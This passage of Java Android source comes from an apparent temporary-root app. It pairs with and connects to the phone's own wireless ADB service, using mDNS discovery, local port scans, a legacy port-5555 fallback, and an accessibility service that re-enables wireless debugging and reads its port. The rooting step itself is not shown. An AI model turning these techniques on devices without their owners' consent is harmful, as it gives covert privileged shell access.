                    .putString("adb_pair_port", String.valueOf(port))
                    .putBoolean("pair_prompt_pending", true).apply();
            append("[*] 找到配对服务 " + host + ":" + port + "，等待通知栏输入配对码\n");
        }
        setStatus("状态：找到配对服务，请在通知栏输入配对码", "#D8B36C");
        Toast.makeText(getApplicationContext(),
                "已找到配对服务，请在通知栏点「输入配对码」",
                Toast.LENGTH_LONG).show();
        PairNotifier.postCodeRequest(this);
    }

    private void showConnectMethodDialog() {
        if (LocalAdb.isConnected()) {
            append("[*] 无线调试已连接\n");
            setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            showMessageCard("WIRELESS", tr("已经连接", "Already connected"),
                    tr("当前无线调试已连接，可以直接点「3. 开始提权」。",
                            "Wireless debugging is connected; you can start rooting now."),
                    C_ACCENT);
            return;
        }
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        SharedPreferences spWireless = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (spWireless.getLong("pair_last_success_time", 0) > 0) {
            addSelectorRow(content, false,
                    tr("用已配对记录连接", "Connect with saved pairing"),
                    tr("无需配对码：IP 未变时只开关无线调试取端口；IP 变化时同时更新 IP 并读取端口",
                            "No pairing code: if the IP is unchanged, only cycle the switch for the port; if the IP changed, refresh the IP too"),
                    C_ACCENT, null, C_MUTED, "",
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            startPairedReconnect();
                        }
                    });
        }
        addSelectorRow(content, false,
                tr("自动发现连接端口", "Auto-discover connection port"),
                tr("推荐 · 扫描无线调试连接服务",
                        "Recommended · scan the wireless debugging service"),
                C_MUTED, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        stopPairDiscovery();
                        connectDiscoveryRounds = 0;
                        beginConnectDiscovery();
                    }
                });
        addSelectorRow(content, false,
                tr("手动输入 IP / 连接端口", "Enter IP / connection port manually"),
                tr("连接端口在无线调试主页", "The connection port is on the wireless debugging screen"),
                C_MUTED, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        showConnectDialog();
                    }
                });
        showChoiceDialog("WIRELESS", tr("连接无线调试", "Connect wireless debugging"),
                tr("选择连接方式", "Choose a connection method"),
                content, tr("取消", "Cancel"), holder, null);
    }

    /**
     * MagicOS keeps the accessibility service in the enabled-services string
     * even when "restricted settings" block it after an app update, so only
     * the AccessibilityManager list (actually bound services) is reliable.
     */
    private boolean isPairingA11yBound() {
        try {
            AccessibilityManager am =
                    (AccessibilityManager) getSystemService(ACCESSIBILITY_SERVICE);
            if (am == null) return false;
            for (AccessibilityServiceInfo info
                    : am.getEnabledAccessibilityServiceList(
                            AccessibilityServiceInfo.FEEDBACK_ALL_MASK)) {
                if (info.getResolveInfo() == null) continue;
                ServiceInfo si = info.getResolveInfo().serviceInfo;
                if (si != null && getPackageName().equals(si.packageName)) return true;
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private static final int LEGACY_ADBD_PORT = 5555;
    private ConnectivityManager wifiConnectivityManager;
    private Network wifiActiveNetwork;
    private volatile String trackedWifiIp = "";
    private volatile boolean wifiCheckInFlight;
    private volatile boolean wifiReconnectInFlight;
    private volatile boolean wifiLostDuringSession;
    private final ConnectivityManager.NetworkCallback wifiNetworkCallback =
            new ConnectivityManager.NetworkCallback() {
        @Override
        public void onAvailable(Network network) {
            wifiActiveNetwork = network;
            onWifiNetworkMaybeChanged(false);
        }

        @Override
        public void onLinkPropertiesChanged(Network network,
                                            android.net.LinkProperties lp) {
            wifiActiveNetwork = network;
            onWifiNetworkMaybeChanged(false);
        }

        @Override
        public void onLost(Network network) {
            if (wifiActiveNetwork != null && wifiActiveNetwork.equals(network)) {
                wifiActiveNetwork = null;
                boolean hadSession = false;
                synchronized (MainActivity.this) {
                    hadSession = LocalAdb.isConnected() || wifiLostDuringSession;
                    if (hadSession) wifiLostDuringSession = true;
                }
                append("[*] WiFi 已断开\n");
                if (Shell.isAdb() && hadSession) {
                    LocalAdb.disconnect();
                    setStatus("状态：WiFi 已断开，等待网络恢复后自动重连…", "#D8B36C");
                }
            }
        }
    };

    private void registerWifiNetworkMonitor() {
        try {
            wifiConnectivityManager =
                    (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            if (wifiConnectivityManager == null) return;
            NetworkRequest request = new NetworkRequest.Builder()
                    .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                    .build();
            wifiConnectivityManager.registerNetworkCallback(request, wifiNetworkCallback);
            String ip = currentWifiIPv4();
            trackedWifiIp = "127.0.0.1".equals(ip) ? "" : ip;
        } catch (Throwable t) {
            append("[-] WiFi 网络监听注册失败: " + t + "\n");
        }
    }

    private void unregisterWifiNetworkMonitor() {
        try {
            if (wifiConnectivityManager != null) {
                wifiConnectivityManager.unregisterNetworkCallback(wifiNetworkCallback);
            }
        } catch (Throwable ignored) {}
        wifiConnectivityManager = null;
    }

    /**
     * Called when a WiFi network appears or its link properties change.
     * Reconnects when (a) wlan IPv4 changed, or (b) WiFi dropped and came
     * back during a wireless-debugging session (same IP is common after a
     * reconnect). Runs off the main thread while waiting for DHCP.
     */
    private void onWifiNetworkMaybeChanged(final boolean fromResume) {
        if (!Shell.isAdb()) return;
        if (wifiCheckInFlight) return;
        wifiCheckInFlight = true;
        new Thread(new Runnable() {
            public void run() {
                try {
                    checkWifiNetworkChanged(fromResume);
                } finally {
                    wifiCheckInFlight = false;
                }
            }
        }).start();
    }

    private void checkWifiNetworkChanged(boolean fromResume) {
        {
            {
                String ip = null;
                for (int i = 0; i < 20; i++) {
                    String cur = currentWifiIPv4();
                    if (cur != null && !cur.isEmpty() && !"127.0.0.1".equals(cur)) {
                        ip = cur;
                        break;
                    }
                    try { Thread.sleep(500L); } catch (Throwable ignored) {}
                }
                if (ip == null) return;
                final String newIp = ip;
                String oldIp;
                boolean lost;
                synchronized (MainActivity.this) {
                    oldIp = trackedWifiIp;
                    lost = wifiLostDuringSession;
                    if (oldIp == null || oldIp.isEmpty()) {
                        // First observation since app start: just remember it.
                        trackedWifiIp = newIp;
                        wifiLostDuringSession = false;
                        return;
                    }
                    if (!newIp.equals(oldIp)) {
                        trackedWifiIp = newIp;
                    } else if (!lost) {
                        return;
                    }
                    wifiLostDuringSession = false;
                }
                boolean changed = oldIp != null && !oldIp.isEmpty()
                        && !newIp.equals(oldIp);
                if (!changed && !lost) return;
                android.util.Log.i("WifiSwitch", "wifi ip " + oldIp + " -> " + newIp
                        + " lost=" + lost);
                if (changed) {
                    append("[*] 检测到 WiFi 网络切换: " + oldIp + " → " + newIp + "\n");
                } else {
                    append("[*] WiFi 已恢复，正在重新连接无线调试…\n");
                }
                reconnectAdb(newIp, "状态：WiFi 已切换，正在重连无线调试…", false);
            }
        }
    }

    private void reconnectAdb(final String newIp, final String statusText,
                              final boolean force) {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        int savedPort = -1;
        try {
            savedPort = Integer.parseInt(sp.getString("adb_connect_port", "-1"));
        } catch (Throwable ignored) {}
        if (savedPort < 1024 || savedPort > 65535) savedPort = -1;
        boolean hadSession = force || LocalAdb.isConnected()
                || (savedPort > 0 && savedPort <= 65535)
                || sp.getBoolean("connect_port_auto_armed", false);
        if (!hadSession) {
            setStatus(statusText, "#D8B36C");
            return;
        }
        if (wifiReconnectInFlight) return;
        wifiReconnectInFlight = true;
        final int port = savedPort;
        new Thread(new Runnable() {
            public void run() {
                try {
                    android.util.Log.i("WifiSwitch", "reconnect to " + newIp
                            + " port=" + port);
                    stopPairDiscovery();
                    stopConnectDiscovery();
                    LocalAdb.disconnect();
                    setStatus(statusText, "#D8B36C");
                    int adbWifi = -1;
                    try {
                        adbWifi = Settings.Global.getInt(getContentResolver(),
                                "adb_wifi_enabled", -1);
                    } catch (Throwable ignored) {}
                    if (adbWifi == 0) {
                        append("[!] 系统无线调试开关已关闭；先尝试 adbd 5555 端口…\n");
                    }
                    boolean ok = false;
                    int okPort = port;
                    if (adbWifi != 0 && port > 0 && port <= 65535) {
                        for (int attempt = 0; attempt < 3 && !ok; attempt++) {
                            try {
                                Thread.sleep(attempt == 0 ? 600L : 1500L);
                            } catch (Throwable ignored) {}
                            try {
                                LocalAdb.init(MainActivity.this);
                                ok = LocalAdb.connect(newIp, port);
                            } catch (Throwable t) {
                                android.util.Log.i("WifiSwitch", "connect failed: " + t);
                            }
                        }
                    }
                    // Fallback: adbd's legacy 5555 listener often survives a
                    // WiFi switch even when the random wireless-debugging port
                    // changed or mDNS is blocked on the new network.
                    if (!ok) {
                        for (String hostTry : new String[]{newIp, "127.0.0.1"}) {
                            if (ok) break;
                            try {
                                LocalAdb.init(MainActivity.this);
                                ok = LocalAdb.connect(hostTry, LEGACY_ADBD_PORT);
                            } catch (Throwable t) {
                                android.util.Log.i("WifiSwitch",
                                        "5555 connect failed: " + t);
                            }
                            if (ok) {
                                okPort = LEGACY_ADBD_PORT;
                            } else {
                                try { Thread.sleep(500L); } catch (Throwable ignored) {}
                            }
                        }
                    }
                    if (ok) {
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putString("adb_host", newIp)
                                .putString("adb_connect_port", String.valueOf(okPort))
                                .putBoolean("connect_port_auto_armed", false).apply();
                        append("[+] 无线调试已自动重连: " + newIp
                                + ":" + okPort + "\n");
                        setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                    } else if (isPairingA11yBound()) {
                        // A11y can re-enable a switch the system turned off
                        // on a network change and read the fresh port from
                        // the Wireless debugging page; do not fall back to
                        // mDNS discovery when pairing already succeeded.
                        armA11yConnect();
                        if (adbWifi == 0) {
                            append("[!] 无线调试开关已关闭（换网络后系统会关闭），"
                                    + "正在由无障碍服务自动打开…\n");
                            setStatus("状态：正在自动打开无线调试…", "#D8B36C");
                        } else {
                            append("[*] 直接重连失败，正在等待无障碍服务读取连接端口…\n");
                            setStatus("状态：正在等待无障碍读取无线调试端口…", "#D8B36C");
                        }
                    } else if (adbWifi == 0) {
                        setStatus("状态：无线调试已关闭，请重新开启后自动重连", "#D88F8F");
                    } else {
                        append("[*] 直接重连失败，正在搜索无线调试连接服务…\n");
                        ui.post(new Runnable() {
                            public void run() {
                                connectDiscoveryRounds = 0;
                                beginConnectDiscovery();
                            }
                        });
                    }
                } finally {
                    wifiReconnectInFlight = false;
                }
            }
        }).start();
    }

    private void syncA11yLogs() {
        try {
            SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
            long seq = sp.getLong("a11y_log_seq", 0);
            long printed = sp.getLong("a11y_log_printed", 0);
            if (seq <= printed) return;
            StringBuilder sb = new StringBuilder();
            long from = Math.max(printed + 1, seq - 40 + 1);
            for (long i = from; i <= seq; i++) {
                String m = sp.getString("a11y_log_" + i, null);
                if (m != null) sb.append("[无障碍] ").append(m).append("\n");
            }
            sp.edit().putLong("a11y_log_printed", seq).apply();
            if (sb.length() > 0) append(sb.toString());
        } catch (Throwable ignored) {}
    }

    /**
     * Called on the worker thread at the start of doRun(). The cached connected
     * flag can be stale after a silent TCP drop; verify with a real shell
     * command and try to reconnect before giving up.
     */
    private boolean ensureWirelessAliveForRun() {
        try {
            if (LocalAdb.isConnected() && LocalAdb.probeAlive()) return true;
        } catch (Throwable ignored) {}
        if (LocalAdb.isConnected()) {
            append("[-] 无线调试连接已失效，正在重新连接…\n");
            LocalAdb.disconnect();
        } else {
            append("[*] 无线调试未连接，正在尝试自动重连…\n");
        }
        setStatus("状态：无线调试未连接，正在自动重连…", "#D8B36C");
        String ip = currentWifiIPv4();
        if (ip != null && !ip.isEmpty() && !"127.0.0.1".equals(ip)) {
            reconnectAdb(ip, "状态：无线调试未连接，正在自动重连…", true);
        }
        long deadline = System.currentTimeMillis() + 25000L;
        while (System.currentTimeMillis() < deadline) {
            try {
                if (LocalAdb.isConnected() && LocalAdb.probeAlive()) return true;
            } catch (Throwable ignored) {}
            try { Thread.sleep(500L); } catch (InterruptedException ie) { return false; }
        }
        return false;
    }

    /** True when the accessibility service is bound and owns the connect phase. */
    private boolean isA11yConnectOwner() {
        if (!Shell.isAdb() || !isPairingA11yBound()) return false;
        return getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getBoolean("connect_port_auto_armed", false);
    }

    private void armA11yConnect() {
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putBoolean("connect_port_auto_armed", true)
                .putLong("connect_port_auto_armed_time", System.currentTimeMillis())
                .apply();
    }

    /** The wireless-debugging host is always this phone; never trust a saved IP. */
    private static String currentWifiIPv4() {
        try {
            java.util.Enumeration<java.net.NetworkInterface> ifaces =
                    java.net.NetworkInterface.getNetworkInterfaces();
            java.net.InetAddress first = null;
            while (ifaces != null && ifaces.hasMoreElements()) {
                java.net.NetworkInterface nif = ifaces.nextElement();
                if (nif.isLoopback() || !nif.isUp()) continue;
                java.util.Enumeration<java.net.InetAddress> addrs = nif.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    java.net.InetAddress a = addrs.nextElement();
                    if (a.isLoopbackAddress() || !(a instanceof java.net.Inet4Address)) continue;
                    String ip = a.getHostAddress();
                    int zone = ip.indexOf('%');
                    if (zone > 0) ip = ip.substring(0, zone);
                    if (nif.getName() != null && nif.getName().startsWith("wlan")) return ip;
                    if (first == null) first = a;
                }
            }
            if (first != null) return first.getHostAddress();
        } catch (Throwable ignored) {}
        return "127.0.0.1";
    }

    private void maybeAutoConnectAfterPair() {
        if (!Shell.isAdb() || LocalAdb.isConnected()) return;
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        long pairTime = sp.getLong("pair_result_time", 0);
        if (!sp.getBoolean("pair_result_ok", false) || pairTime <= 0) return;
        if (pairTime <= lastAutoConnectPairTime) return;
        lastAutoConnectPairTime = pairTime;
        stopPairDiscovery();
        if (isPairingA11yBound()) {
            // The accessibility service owns this connection (auto pairing or
            // notification pairing): it reads the fresh port from the Wireless
            // debugging page and connects on a worker thread. Never fall back
            // to old ports / mDNS discovery here — that made a successful
            // manual pairing immediately start "搜索无线调试连接服务".
            if (!sp.getBoolean("connect_port_auto_armed", false)) {
                armA11yConnect();
            }
            append("[*] 配对成功，无障碍服务正在读取连接端口并连接…\n");
            setStatus("状态：配对成功，正在自动连接无线调试…", "#D8B36C");
            connectDiscoveryRounds = 0;
            return;
        }
        sp.edit().putBoolean("connect_port_auto_armed", false).apply();
        append("[*] 配对成功，正在连接无线调试…\n");
        final String host = currentWifiIPv4();
        int lastPort = -1;
        try {
            lastPort = Integer.parseInt(sp.getString("adb_connect_port", "-1"));
        } catch (Throwable ignored) {}
        if (lastPort < 1024 || lastPort > 65535) lastPort = -1;
        final int port = lastPort;
        if (port > 0 && port <= 65535) {
            new Thread(new Runnable() {
                public void run() {
                    boolean ok = false;
                    for (int attempt = 0; attempt < 2 && !ok; attempt++) {
                        try {
                            Thread.sleep(attempt == 0 ? 300L : 1500L);
                        } catch (Throwable ignored) {}
                        try {
                            LocalAdb.init(MainActivity.this);
                            ok = LocalAdb.connect(host, port);
                        } catch (Throwable ignored) {}
                    }
                    if (!ok) {
                        for (String cand : new String[]{host, "127.0.0.1"}) {
                            if (ok) break;
                            try {
                                LocalAdb.init(MainActivity.this);
                                ok = LocalAdb.connect(cand, LEGACY_ADBD_PORT);
                            } catch (Throwable ignored) {}
                        }
                    }
                    if (ok) {
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putBoolean("connect_port_auto_armed", false).apply();
                        PairNotifier.cancelAll(MainActivity.this);
                        append("[*] 无线调试已连接（上次连接端口）\n");
                        setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                    } else if (!LocalAdb.isConnected()) {
                        ui.post(new Runnable() {
                            public void run() {
                                beginConnectDiscovery();
                            }
                        });
                    }
                }
            }).start();
        } else {
            beginConnectDiscovery();
        }
    }

    private void acquireMulticastLock() {
        try {
            if (multicastLock == null) {
                WifiManager wm = (WifiManager) getApplicationContext()
                        .getSystemService(Context.WIFI_SERVICE);
                if (wm == null) return;
                multicastLock = wm.createMulticastLock("temproot-mdns");
                multicastLock.setReferenceCounted(false);
            }
            multicastLock.acquire();
        } catch (Throwable ignored) {}
    }

    private void releaseMulticastLock() {
        try {
            if (multicastLock != null && multicastLock.isHeld()) {
                multicastLock.release();
            }
        } catch (Throwable ignored) {}
    }

    private void beginConnectDiscovery() {
        if (LocalAdb.isConnected()) {
            setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            return;
        }
        if (!LocalAdb.init(this)) {
            append("[-] ADB 组件初始化失败\n");
            setStatus("状态：ADB 组件初始化失败", "#D88F8F");
            return;
        }
        if (nsdManager == null) {
            nsdManager = (NsdManager) getSystemService(Context.NSD_SERVICE);
        }
        if (nsdManager == null) {
            append("[-] 系统不支持 mDNS 服务发现\n");
            setStatus("状态：系统不支持自动连接，请手动连接", "#D88F8F");
            return;
        }
        stopConnectDiscovery();
        acquireMulticastLock();
        final int discoveryGeneration = ++connectDiscoveryGeneration;
        append("[*] 正在搜索无线调试连接服务…\n");
        setStatus("状态：正在自动查找并连接无线调试…", "#D8B36C");
        connectDiscovery = new NsdManager.DiscoveryListener() {
            public void onStartDiscoveryFailed(String serviceType, int errorCode) {
                if (discoveryGeneration != connectDiscoveryGeneration) return;
                append("[-] 启动连接服务搜索失败: " + errorCode + "\n");
                setStatus("状态：连接服务搜索失败，请手动连接", "#D88F8F");
                connectDiscovery = null;
                connectDiscoveryRunning = false;
            }

            public void onStopDiscoveryFailed(String serviceType, int errorCode) {
                append("[-] 停止连接服务搜索失败: " + errorCode + "\n");
            }

            public void onDiscoveryStarted(String serviceType) {
                if (discoveryGeneration != connectDiscoveryGeneration) return;
                connectDiscoveryRunning = true;
            }

            public void onDiscoveryStopped(String serviceType) {
                if (discoveryGeneration != connectDiscoveryGeneration) return;
                connectDiscoveryRunning = false;
            }

            public void onServiceFound(NsdServiceInfo serviceInfo) {
                if (discoveryGeneration != connectDiscoveryGeneration
                        || !connectDiscoveryRunning) return;
                try {
                    nsdManager.resolveService(serviceInfo, new NsdManager.ResolveListener() {
                        public void onResolveFailed(NsdServiceInfo info, int errorCode) {
                            append("[-] 解析连接服务失败: " + errorCode + "\n");
                        }

                        public void onServiceResolved(NsdServiceInfo info) {
                            if (discoveryGeneration != connectDiscoveryGeneration
                                    || !connectDiscoveryRunning) return;
                            String host = "";
                            try {
                                if (info.getHost() != null) host = info.getHost().getHostAddress();
                            } catch (Throwable ignored) {}
                            int port = info.getPort();
                            if (host == null || host.isEmpty() || port <= 0) return;
                            String reachableHost = firstReachableHost(host, port);
                            if (reachableHost == null) {
                                append("[-] 忽略不可达的连接服务 " + host + ":" + port + "\n");
                                return;
                            }
                            connectDiscoveryRunning = false;
                            stopConnectDiscovery();
                            connectDiscovered(reachableHost, port);
                        }
                    });
                } catch (Throwable t) {
                    append("[-] 解析连接服务异常: " + t + "\n");
                }
            }

            public void onServiceLost(NsdServiceInfo serviceInfo) {
            }
        };
        connectDiscoveryRunning = true;
        try {
            nsdManager.discoverServices(NSD_CONNECT_TYPE, NsdManager.PROTOCOL_DNS_SD, connectDiscovery);
        } catch (Throwable t) {
            append("[-] 启动连接服务搜索异常: " + t + "\n");
            setStatus("状态：连接服务搜索失败，请手动连接", "#D88F8F");
            stopConnectDiscovery();
            return;
        }
        connectDiscoveryTimeout = new Runnable() {
            public void run() {
                if (discoveryGeneration != connectDiscoveryGeneration
                        || !connectDiscoveryRunning) return;
                stopConnectDiscovery();
                connectDiscoveryRounds++;
                if (LocalAdb.isConnected()) {
                    setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                    return;
                }
                if (connectDiscoveryRounds < 4) {
                    append("[*] 第 " + connectDiscoveryRounds
                            + " 轮未发现连接服务，自动重试（共 4 轮）…\n");
                    ui.postDelayed(new Runnable() {
                        public void run() {
                            if (!Shell.isAdb() || LocalAdb.isConnected()) return;
                            beginConnectDiscovery();
                        }
                    }, 4000L);
                    return;
                }
                append("[-] mDNS 未发现连接服务，尝试扫描本机端口寻找无线调试端口…\n");
                final String scanIp = currentWifiIPv4();
                new Thread(new Runnable() {
                    public void run() {
                        int scanned = LocalAdb.findAndConnectWireless(scanIp);
                        append("[*] 本机端口扫描: " + LocalAdb.lastScanInfo + "\n");
                        if (scanned > 0) {
                            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                    .putString("adb_host",
                                            scanIp == null || scanIp.isEmpty()
                                                    ? "127.0.0.1" : scanIp)
                                    .putString("adb_connect_port", String.valueOf(scanned))
                                    .putBoolean("connect_port_auto_armed", false).apply();
                            PairNotifier.cancelAll(MainActivity.this);
                            append("[*] 通过本机端口扫描找到无线调试端口 " + scanned + "\n");
                            setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                            return;
                        }
                        append("[-] 等待无线调试连接服务超时\n");
                        setStatus("状态：未发现连接服务，请确认无线调试已开启后重试", "#D88F8F");
                        if (isPairingAccessibilityEnabled()) {
                            append("[!] 请回到系统 设置 → 无线调试 主页停留几秒，"
                                    + "APP 会自动读取连接端口并连接\n");
                        }
                    }
                }).start();
            }
        };
        ui.postDelayed(connectDiscoveryTimeout, 30000L);
    }

    private void stopConnectDiscovery() {
        releaseMulticastLock();
        if (connectDiscoveryTimeout != null) {
            ui.removeCallbacks(connectDiscoveryTimeout);
            connectDiscoveryTimeout = null;
        }
        if (nsdManager != null && connectDiscovery != null) {
            try { nsdManager.stopServiceDiscovery(connectDiscovery); } catch (Throwable ignored) {}
        }
        connectDiscovery = null;
        connectDiscoveryRunning = false;
    }

    private void connectDiscovered(final String host, final int port) {
        setStatus("状态：正在连接无线调试…", "#D8B36C");
        append("[*] 发现无线调试连接服务 " + host + ":" + port + "，正在连接…\n");
        // NSD may resolve the service to any interface address; the peer is
        // always this phone, so also try the live wlan IP and loopback.
        final String wlan = currentWifiIPv4();
        new Thread(new Runnable() {
            public void run() {
                boolean ok = false;
                String err = "";
                String usedHost = host;
                int usedPort = port;
                String[] hosts = {host};
                if (!wlan.equals(host)) {
                    hosts = new String[]{host, wlan, "127.0.0.1"};
                }
                for (String cand : hosts) {
                    if (LocalAdb.isConnected()) { ok = true; usedHost = wlan; break; }
                    try {
                        LocalAdb.init(MainActivity.this);
                        ok = LocalAdb.connect(cand, port);
                    } catch (Throwable t) {
                        err = t.toString();
                    }
                    if (ok) { usedHost = cand; break; }
                    try { Thread.sleep(600L); } catch (Throwable ignored) {}
                }
                // adbd's legacy 5555 listener is a reliable fallback when the
                // discovered port was rejected or the network blocks mDNS.
                if (!ok) {
                    for (String cand : new String[]{wlan, "127.0.0.1"}) {
                        if (LocalAdb.isConnected()) { ok = true; usedHost = cand; break; }
                        try {
                            LocalAdb.init(MainActivity.this);
                            ok = LocalAdb.connect(cand, LEGACY_ADBD_PORT);
                        } catch (Throwable t) {
                            err = t.toString();
                        }
                        if (ok) { usedHost = cand; usedPort = LEGACY_ADBD_PORT; break; }
                        try { Thread.sleep(400L); } catch (Throwable ignored) {}
                    }
                }
                if (!ok) {
                    append("[*] 正在扫描本机端口寻找无线调试端口…\n");
                    String scanIp2 = currentWifiIPv4();
                    int scanned = LocalAdb.findAndConnectWireless(scanIp2);
                    append("[*] 本机端口扫描: " + LocalAdb.lastScanInfo + "\n");
                    if (scanned > 0) {
                        ok = true;
                        usedHost = scanIp2 == null || scanIp2.isEmpty()
                                ? "127.0.0.1" : scanIp2;
                        usedPort = scanned;
                        append("[*] 通过本机端口扫描找到无线调试端口 " + scanned + "\n");
                    }
                }
                if (!ok) {
                    // Another path (accessibility port reader / last known port)
                    // may have connected while this attempt was in flight.
                    try { Thread.sleep(800L); } catch (Throwable ignored) {}
                    ok = LocalAdb.isConnected();
                    if (ok) usedHost = wlan;
                }
                if (ok) {
                    getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                            .putString("adb_host", usedHost)
                            .putString("adb_connect_port", String.valueOf(usedPort))
                            .putBoolean("connect_port_auto_armed", false).apply();
                    PairNotifier.cancelAll(MainActivity.this);
                    append("[*] 无线调试已连接\n");
                    setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                } else {
                    append("[-] 自动连接无线调试失败"
                            + (err.isEmpty() ? "（ADB 未接受连接）" : ": " + err) + "\n");
                    setStatus("状态：连接失败，请检查无线调试状态/配对", "#D88F8F");
                }
            }
        }).start();
    }

    private void showConnectDialog() {
        final SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "输入无线调试主页显示的 IP 地址和端口（连接端口，不是配对端口）。"
                        + "首次使用前必须先用「配对无线调试」完成配对。",
                "Enter the IP address and port shown on the wireless debugging screen "
                        + "(the connection port, not the pairing port). Pair with step 1 first."),
                C_MUTED);
        final EditText host = addDialogField(content,
                tr("IP 地址 / 主机", "IP address / host"),
                sp.getString("adb_host", "127.0.0.1"),
                "例如 192.168.1.20 或 127.0.0.1",
                InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_URI);
        final EditText port = addDialogField(content,
                tr("连接端口", "Connection port"),
                "", "无线调试主页显示的端口",
                InputType.TYPE_CLASS_NUMBER);
        addFormButtons(content, holder, tr("连接", "Connect"), new Runnable() {
            public void run() {
                submitConnectInputs(holder, host, port, sp);
            }
        });
        showCardDialog("WIRELESS", tr("连接无线调试", "Connect wireless debugging"),
                tr("填写连接端口信息", "Enter the connection port details"),
                content, "", null, holder, null, 0.68f);
    }

    private void submitConnectInputs(final Dialog[] holder, final EditText host,
                                     final EditText port, final SharedPreferences sp) {
        final String h = host.getText().toString().trim();
        final String ps = port.getText().toString().trim();
        int pt;
        try { pt = Integer.parseInt(ps); } catch (Throwable t) { pt = -1; }
        final int connectPort = pt;
        if (h.isEmpty() || pt <= 0 || pt > 65535) {
            showMessageCard("WIRELESS", tr("输入不完整", "Incomplete input"),
                    tr("请检查 IP/主机和连接端口。",
                            "Check the IP/host and connection port."));
            return;
        }
        if (holder[0] != null) holder[0].dismiss();
        sp.edit().putString("adb_host", h)
                .putString("adb_connect_port", ps).apply();
        setStatus("状态：正在连接无线调试…", "#D8B36C");
        append("[*] 正在连接无线调试 " + h + ":" + pt + "…\n");
        new Thread(new Runnable() {
            public void run() {
                try {
                    boolean ok = LocalAdb.connect(h, connectPort);
                    if (ok) {
                        append("[*] 无线调试已连接\n");
                        setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                    } else {
                        append("[-] 无线调试连接失败（ADB 未接受连接）\n");
                        setStatus("状态：连接失败，请检查端口/配对", "#D88F8F");
                    }
                } catch (Throwable t) {
                    append("[-] 连接异常: " + t + "\n");
                    setStatus("状态：连接失败，请查看日志", "#D88F8F");
                }
            }
        }).start();
    }

    private void setStatus(final String s, final String color) {
        ui.post(new Runnable() {
            public void run() {
                String text = s.startsWith("状态：") ? s.substring(3) : s;
                int textColor;
                if ("#A8D5BA".equals(color)) {
                    textColor = C_ACCENT;
                } else if ("#D8B36C".equals(color)) {
                    textColor = C_WARN;
                } else if ("#D88F8F".equals(color)) {
                    textColor = C_RED;
                } else {
                    textColor = Color.parseColor(color);
                }
                updateStatusFromText(text, textColor);
            }
        });
    }

    private void setStatusCard(String title, String subtitle, String pill,
                               int color, int progress) {
        if (channelStatus == null) return;
        channelStatus.setText(title);
        channelStatus.setTextColor(C_TEXT);
        if (statusCardSubtitle != null) {
            statusCardSubtitle.setText(subtitle);
        }
        if (statusCardPill != null) {
            statusCardPill.setText("● " + pill);
            statusCardPill.setTextColor(color);
            statusCardPill.setBackground(rounded(C_BTN, color, 20));
        }
        setStatusProgress(progress, color);
    }

    private void setStatusProgress(int progress, int color) {
        if (statusProgressFill == null || statusProgressRest == null) return;
        int p = Math.max(6, Math.min(100, progress));
        LinearLayout.LayoutParams fillLp =
                (LinearLayout.LayoutParams) statusProgressFill.getLayoutParams();
        fillLp.weight = p;
        statusProgressFill.setLayoutParams(fillLp);
        LinearLayout.LayoutParams restLp =
                (LinearLayout.LayoutParams) statusProgressRest.getLayoutParams();
        restLp.weight = 100 - p;
        statusProgressRest.setLayoutParams(restLp);
        statusProgressFill.setBackground(rounded(color, 0, 4));
    }

    private void updateStatusFromText(String text, int color) {
        String t = text == null ? "" : text.trim();
        String title = t;
        String subtitle = tr("请按提示完成操作", "Follow the prompt");
        String pill = tr("待连接", "Waiting");
        int pillColor = color;
        int progress = 8;

        if (t.contains("Shizuku 未运行")) {
            title = tr("Shizuku 未运行", "Shizuku is not running");
            subtitle = tr("先通过无线调试启动原版 Shizuku 服务",
                    "Start the official Shizuku service through wireless debugging");
            pill = tr("待连接", "Waiting");
            pillColor = C_WARN;
            progress = 8;
        } else if (t.contains("Root 已就绪") || t.contains("ROOT 成功")
                || t.contains("临时 root 已生效")) {
            title = tr("Root 已就绪", "Root ready");
            subtitle = tr("复用本次启动已加载的模块",
                    "Reuse the module loaded during this boot");
            pill = tr("已提权", "Rooted");
            pillColor = C_ACCENT;
            progress = 100;
        } else if (t.contains("正在提权")) {
            title = tr("正在提权", "Rooting");
            subtitle = tr("请勿退出，保持屏幕开启", "Do not leave; keep the screen on");
            pill = tr("进行中", "Running");
            pillColor = C_WARN;
            progress = 55;
        } else if (t.contains("等待操作")) {
            subtitle = tr("选择运行模式并连接通道",
